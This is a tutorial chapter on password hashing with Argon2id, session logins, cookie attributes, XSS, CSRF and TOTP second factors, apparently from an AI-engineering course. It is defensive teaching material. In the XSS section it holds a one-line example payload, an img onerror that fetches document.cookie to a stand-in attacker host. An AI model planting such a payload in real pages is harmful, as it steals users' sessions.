# 2: Passwords, sessions and cookies

**[Topic 1: Authentication: who are you?](../README.md#topic-1-authentication-who-are-you)** · **Sub-topic 2 of 12** · [All topics](../README.md) · [Exercises for Topic 1](exercises/tasks.md) · [For later](../../START_HERE.md#the-core-notes)

**Previous:** [1: Authentication and authorisation basics](01_auth_basics.md) · **Next:** [3: API keys](03_api_keys.md)

---

## Overview

The oldest and still most frequent way of logging in: a password is sent once, and afterwards a **cookie** proves with each request that you've already done this. Even if a finished service does this for you later, you should know once how it works, because the mistakes in it are asked about in interviews and found in real systems.

**After this sub-topic you can**

- store passwords in such a way that a stolen database doesn't reveal them
- build a login with sessions
- explain the attributes of a cookie
- describe CSRF and XSS and protect yourself against them
- add a second factor

**Why an AI Engineer needs it:** the web interface of your AI application is a normal website. If the session is stolen, the attacker sees all conversations of the user.

## 1. Never store passwords, only their hash

A **hash** is a one-way function: from the password you get the hash, but not back. If the database is stolen, there are no passwords in it. But not every hash is suitable:

```python
import hashlib
import time

start = time.perf_counter()
for n in range(200_000):
    hashlib.sha256(f"password{n}".encode()).hexdigest()
print("200,000 attempts with SHA-256 in under a second:", time.perf_counter() - start < 1)       # True
```

SHA-256 is **fast**, and that's exactly the problem. A graphics card tries billions per second. With this, every password from a list of the most frequent ones is found within seconds.

For passwords, there are functions that are deliberately slow and need a lot of memory. Today's recommendation is **Argon2id**:

```shell
uv add "pwdlib[argon2]"
```

```python
from pwdlib import PasswordHash

hasher = PasswordHash.recommended()
a, b = hasher.hash("correct horse battery"), hasher.hash("correct horse battery")
print(a[:30])
print(a == b)
print(hasher.verify("correct horse battery", a), hasher.verify("wrong", a))
```

```text
$argon2id$v=19$m=65536,t=3,p=4
False
True False
```

- `m=65536`: needs 64 MB of memory per attempt. This makes it expensive to try many at the same time.
- The two hashes are different, although the password is the same. Each contains a random **salt**. So an attacker can't see who has the same password, and can't use finished tables.
- Everything that's necessary for checking is in the text itself. You save this one string.

If the recommended settings become stronger later, you renew the hash at the next login: `verify_and_update` returns a new one if necessary.

**Rules for passwords** today (NIST): at least 8, better 15 characters, up to 64 and more allowed, all characters allowed, no forced mixture of special characters, no regular change without a reason. Instead, compare with lists of leaked passwords. "Summer2026!" fulfils all the old rules and is one of the first to be tried.

```text
register:   "sunshine" + salt x7f2  ->  slow hash  ->  stored: x7f2 + 91be...
log in:     "sunshine" + salt x7f2  ->  slow hash  ->  91be...  same?  ->  let in

two users with the same password:
asha        "sunshine" + salt x7f2  ->  91be...
ben         "sunshine" + salt k03d  ->  c4a8...      nobody can see that they're the same
```

**How to read this diagram**

The first two lines show registering and logging in, and the two at the bottom show why there's a salt.

1. **Registering:** a random value, the salt, is added to the password. A deliberately slow hash is calculated from both. Only the salt and the hash are stored.
2. **Logging in:** the same salt is added to the password that was entered, and the hash is calculated again. If the results are the same, the password was right. The password itself doesn't need to be stored anywhere.
3. **Asha and Ben have the same password.** Because their salts are different, their hashes look completely different. A thief can't see that they're the same, and has to attack each one separately.

And why slow? A tenth of a second doesn't bother anybody when logging in. For somebody who wants to try out a billion passwords, it's years.

## 2. The login

```mermaid
sequenceDiagram
    participant B as Browser
    participant S as Server
    participant D as Session store
    B->>S: POST /login, name and password
    S->>S: check the hash
    S->>D: new random session ID, user 1, valid 8 hours
    S-->>B: Set-Cookie with sid, HttpOnly, Secure, SameSite=Lax
    B->>S: GET /conversations, Cookie: sid=...
    S->>D: whose is it, still valid?
    S-->>B: the data
```

**How to read this diagram**

On the left is the browser, in the middle your server, and on the right a store for the sessions. Time runs from top to bottom.

1. **Logging in:** the browser sends the name and password, and the server checks the hash.
2. **The server creates a random session ID** and notes: this ID belongs to user 1 and is valid for 8 hours.
3. **The browser gets the ID as a cookie.**
4. **With every further request, the browser sends the cookie along by itself.** You don't have to write any code for this.
5. **The server looks it up:** whose is it, and is it still valid?

The cookie itself contains no information, only a random number. That's a great advantage when logging out: you delete the entry on the right, and the cookie is worthless immediately. With a JWT, that isn't so simple.

```python
import secrets
from datetime import UTC, datetime, timedelta

USERS = {"asha@example.com": {"id": 1, "hash": a}}
DUMMY = hasher.hash("nobody has this password")
SESSIONS: dict[str, dict] = {}
FAILED: dict[str, list[datetime]] = {}

def login(email: str, password: str, now: datetime) -> str | None:
    email = email.strip().lower()
    recent = [t for t in FAILED.get(email, []) if now - t < timedelta(minutes=15)]
    if len(recent) >= 5:
        return None                                            # slow down guessing
    user = USERS.get(email)
    ok = hasher.verify(password, user["hash"] if user else DUMMY)
    if not (user and ok):
        FAILED[email] = [*recent, now]
        return None
    FAILED.pop(email, None)
    sid = secrets.token_urlsafe(32)                            # 256 bits of randomness, can't be guessed
    SESSIONS[hashlib.sha256(sid.encode()).hexdigest()] = {"user_id": user["id"], "expires": now + timedelta(hours=8)}
    return sid

def current_user(sid: str | None, now: datetime) -> int | None:
    s = SESSIONS.get(hashlib.sha256((sid or "").encode()).hexdigest())
    return s["user_id"] if s and s["expires"] > now else None

def logout_everywhere(user_id: int) -> int:
    gone = [k for k, s in SESSIONS.items() if s["user_id"] == user_id]
    for k in gone:
        del SESSIONS[k]
    return len(gone)

now = datetime(2026, 12, 28, 9, 0, tzinfo=UTC)
sid = login("Asha@example.com ", "correct horse battery", now)
print(current_user(sid, now), current_user(sid, now + timedelta(hours=9)), current_user("made-up", now))     # 1 None None
print(login("asha@example.com", "wrong", now), logout_everywhere(1), current_user(sid, now))                 # None 1 None
```

Details that make the difference between a good and a bad login:

- **The same answer** for "email unknown" and "password wrong". Otherwise somebody can find out who has an account with you. That's also why the password is checked against a dummy hash if the user doesn't exist: otherwise the answer would come faster, and that also reveals it.
- **`secrets`**, never `random`. The numbers from `random` can be predicted.
- The database only contains the **hash of the session ID**. A stolen database then doesn't contain usable sessions.
- **A new ID after the login**, even if there was already one before.
- After changing the password: **all other sessions end**.

The great advantage of sessions: you can end one immediately. This isn't possible so easily with a JWT ([4: JWT access and refresh tokens](04_jwt.md)).

## 3. The cookie

A cookie is a small text that the browser stores and sends along **automatically** with each request to this website. This is convenient and dangerous. The attributes decide:

```text
Set-Cookie: __Host-sid=k3J...; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=28800
```

| Attribute | Effect | Protects against |
|---|---|---|
| `HttpOnly` | JavaScript can't read it | Theft through XSS |
| `Secure` | Only over HTTPS | Listening in |
| `SameSite=Lax` | Isn't sent along with POST requests from other websites | CSRF |
| `Max-Age` | When it expires | Forgotten sessions |
| `__Host-` in the name | Only for exactly this address | Other subdomains setting it |

In FastAPI:

```python
from fastapi import FastAPI, Response
from fastapi.testclient import TestClient

app = FastAPI()

@app.post("/login")
def do_login(response: Response):
    response.set_cookie("__Host-sid", "k3J", max_age=28800, path="/", httponly=True, secure=True, samesite="lax")
    return {"ok": True}

print(TestClient(app, base_url="https://test").post("/login").headers["set-cookie"])
# __Host-sid=k3J; HttpOnly; Max-Age=28800; Path=/; SameSite=lax; Secure
```

## 4. Two attacks that you have to know

**XSS** (cross-site scripting): somebody gets your page to execute foreign JavaScript. For AI applications, there's a special way: the model writes HTML, and your page displays it unchecked. The HTML can come from a document that the model has read.

```python
import html

answer = 'See <img src=x onerror="fetch(\'https://evil.example/?c=\' + document.cookie)">'
print(html.escape(answer)[:60])        # See &lt;img src=x onerror=&quot;fetch(&#x27;https://evil.exa
```

- Always escape texts, or use a framework that does this by default (React does, as long as you don't use `dangerouslySetInnerHTML`).
- Render Markdown from the model only with a library that cleans HTML.
- A **Content Security Policy** as a second layer: which scripts and images may be loaded at all?
- `HttpOnly`, so that a script at least can't read the cookie.

**CSRF** (cross-site request forgery): you're logged in to your bank and open another page. It secretly sends a form to the bank. The browser attaches the cookie automatically, and the bank thinks it was you.

- `SameSite=Lax` prevents most of it, and browsers mostly do this by default today.
- Never change anything with GET. `Lax` lets GET through when somebody clicks on a link.
- For important actions, in addition a **CSRF token**: a random value in the form that the foreign page doesn't know. Or check the header `Origin`.
- APIs with a token in the `Authorization` header aren't affected, because the browser doesn't attach this by itself.

```mermaid
flowchart TB
    subgraph X["XSS: foreign script in YOUR page"]
        A["text with a hidden script"] --> B["your page shows it unchecked"] --> C["the script acts as the user"]
    end
    subgraph Y["CSRF: a foreign page uses the cookie"]
        D["user is logged in"] --> E["visits evil.com"] --> F["it sends a form to your site,<br/>the browser adds the cookie"]
    end
    C --> G["against it: escape output,<br/>HttpOnly cookie"]
    F --> H["against it: SameSite cookie,<br/>CSRF token"]
```

**How to read this diagram**

There are two attacks with similar names. Look at **where** the harmful part is in each of them.

1. **XSS, upper box:** somebody writes a comment that has a script hidden in it. Your page shows it without checking it, and the script runs **in your page**. It can do everything that the user can.
2. **CSRF, lower box:** the harmful part is on **a foreign page**. The user is logged in with you and visits evil.com. This page secretly sends a form to your site. The browser adds the cookie automatically, and to your server it looks like a real request.

At the bottom are the countermeasures. Against XSS: escape the output, and use an HttpOnly cookie that no script can read. Against CSRF: a SameSite cookie that isn't sent along from foreign pages.

For AI applications: the answer of a model is also foreign text. If you insert it as HTML without checking it, you've got XSS.

## 5. The second factor

The widespread six-digit codes from an app (**TOTP**) are astonishingly simple: a shared secret and the current time, in steps of 30 seconds:

```python
import base64
import hmac
import struct

def totp(secret: str, at: int, step: int = 30) -> str:
    key = base64.b32decode(secret)
    digest = hmac.new(key, struct.pack(">Q", at // step), hashlib.sha1).digest()
    offset = digest[-1] & 0x0F
    return f"{(struct.unpack('>I', digest[offset:offset + 4])[0] & 0x7FFFFFFF) % 1_000_000:06d}"

def check_code(secret: str, code: str, at: int) -> bool:
    return any(hmac.compare_digest(totp(secret, at + d), code) for d in (-30, 0, 30))      # the clock may be slightly off

SECRET = "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ"                    # the test value from the standard
print(totp(SECRET, 59), check_code(SECRET, "287082", 80), check_code(SECRET, "287082", 500))    # 287082 True False
```

`hmac.compare_digest` compares in constant time. An ordinary `==` stops at the first difference, and from the duration, somebody could guess character by character.

Order of the methods by strength: passkey or security key, then app with a code, then SMS (can be redirected), then nothing. Think of backup codes for the case that the phone is lost. And of the weakest point: if "I've lost my phone" is solved with an email, then the email account is the real protection.

## 6. Forgotten password

A random token, valid for 30 minutes, usable once, saved only as a hash, sent as a link. The answer is always "If this address is known to us, we've sent an email", whether it exists or not. After the change, all sessions end, and a message goes to the user.

You see: login, blocking, reset, MFA, recovery. That's weeks of work with many possibilities for mistakes. That's why the recommendation is: for real products, use a finished service.

## How an AI Engineer uses this

An internal AI tool has a self-made login. You're asked to look over it, and find in one hour:

- Passwords as SHA-256 without a salt.
- "User doesn't exist" as an error message.
- The session ID is `user_id` plus a timestamp. You could have guessed your colleague's.
- The answer of the model is inserted into the page as HTML.

Because everybody in the company already has an account, you don't repair the first three. You replace the login with the company account through OpenID Connect ([5: OAuth 2.0, OpenID Connect and SSO](05_oauth_and_oidc.md)), and delete the table with the passwords. The best password database is the one you don't have. The fourth point remains, and you take a Markdown library that cleans HTML.

## Common mistakes

- SHA-256 or MD5 for passwords.
- `random` for session IDs.
- A cookie without `HttpOnly` and `Secure`.
- Logging out only deletes the cookie and not the session on the server.
- Storing tokens in `localStorage`: every script on the page can read them.
- Displaying the output of a model as HTML.
- Changing data with GET.

## Interview questions with answers

**Question 1: How do you store passwords?**

**Answer:** Not at all, if I can use an existing login service. If I have to, then only as a hash with a slow procedure that needs a lot of memory, today Argon2id, with a random salt per password. The library takes care of both. General hashes such as SHA-256 are too fast, so an attacker can try billions per second. In addition, I limit attempts, compare with leaked passwords, and offer a second factor.

**Why it matters:** This question is asked nearly everywhere. "Encrypted" as an answer is wrong, because what's encrypted can be decrypted.

**Real example:** During a migration, we didn't have the old passwords, of course. We hashed the old SHA-256 hashes again with Argon2, and at the next login of each user, replaced them with a proper one.

**Follow-up:** What does the salt do? **Answer:** It ensures that the same password gives different hashes. So nobody can use finished tables or see who has the same password. It isn't secret.

---

**Question 2: Session cookie or JWT for a web application?**

**Answer:** For an ordinary web application with its own backend, a session cookie: `HttpOnly`, `Secure`, `SameSite=Lax`. It can be ended on the server at any time, and JavaScript can't read it. The price is one query per request, which is irrelevant with Redis. JWTs are worth it if several independent services have to check the identity without asking a central place. Then short-lived, and with a refresh token.

**Why it matters:** Many choose JWT out of habit and then have no logout.

**Real example:** An application stored JWTs in `localStorage`. Through a hole in a Markdown component, they could have been read. With a cookie, that wouldn't have been possible.

**Follow-up:** Isn't CSRF a problem with cookies? **Answer:** Yes, so `SameSite=Lax`, no changes with GET, and for important actions a CSRF token or a check of `Origin`.

### More questions, short answers

1. **Why the same error message for a wrong name and a wrong password?** So that nobody finds out which accounts exist.
2. **What does `HttpOnly` do?** JavaScript can't read the cookie.
3. **Why `compare_digest`?** The comparison always takes the same time and so reveals nothing.
4. **Which second factor is the strongest?** Passkey or security key.

## Quick revision

- Argon2id with a salt, never a fast hash.
- Session: long random ID, hash in the store, expiry.
- Cookie: HttpOnly, Secure, SameSite, Max-Age.
- XSS: escape everything, also what the model writes.
- CSRF: SameSite, no GET with effects.
- For real products, a finished login service.

## Quick self-check

1. A database with Argon2 hashes is stolen. Are the passwords safe?
2. Your user clicks on "Log out". What has to happen on the server?
3. Why isn't a token in the `Authorization` header affected by CSRF?

<details>
<summary>Answers</summary>

1. Good ones yes, for a long time. Very simple ones such as "123456" will still be guessed. So: inform the users and have them changed.
2. The session is deleted, and not only the cookie in the browser.
3. The browser doesn't attach it by itself. The foreign page would have to know the token.

</details>

## Resources

- [OWASP: password storage](https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html): current settings
- [MDN: using HTTP cookies](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Cookies): all attributes
- [Have I Been Pwned: passwords](https://haveibeenpwned.com/Passwords): check against leaked passwords

---

**Practise:** [the exercises for Topic 1](exercises/tasks.md) cover all the sub-topics of Authentication: who are you?.

**Previous:** [1: Authentication and authorisation basics](01_auth_basics.md) · **Next:** [3: API keys](03_api_keys.md)

*Last checked: December 2026 · [What was tested](../../START_HERE.md#what-was-tested-and-what-wasnt) · [Report a mistake](https://github.com/bharadwajnadiminti/ai-journey/issues/new?title=Mistake%20in%2010_auth_and_ai_security/topic_01_authentication/02_passwords_sessions_cookies.md)*
